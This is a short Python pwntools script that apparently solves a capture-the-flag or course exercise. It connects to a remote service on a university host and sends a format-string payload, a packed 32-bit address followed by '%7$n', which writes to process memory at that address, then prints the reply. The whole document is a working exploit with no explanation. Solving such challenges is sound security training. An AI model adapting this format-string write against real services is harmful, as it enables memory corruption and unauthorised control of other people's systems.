from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25193

io = remote(HOST, PORT)

payload = p32(0x0804c040) + b"%7$n"

io.sendline(payload)

response = io.recvall().decode("latin-1")

print(response)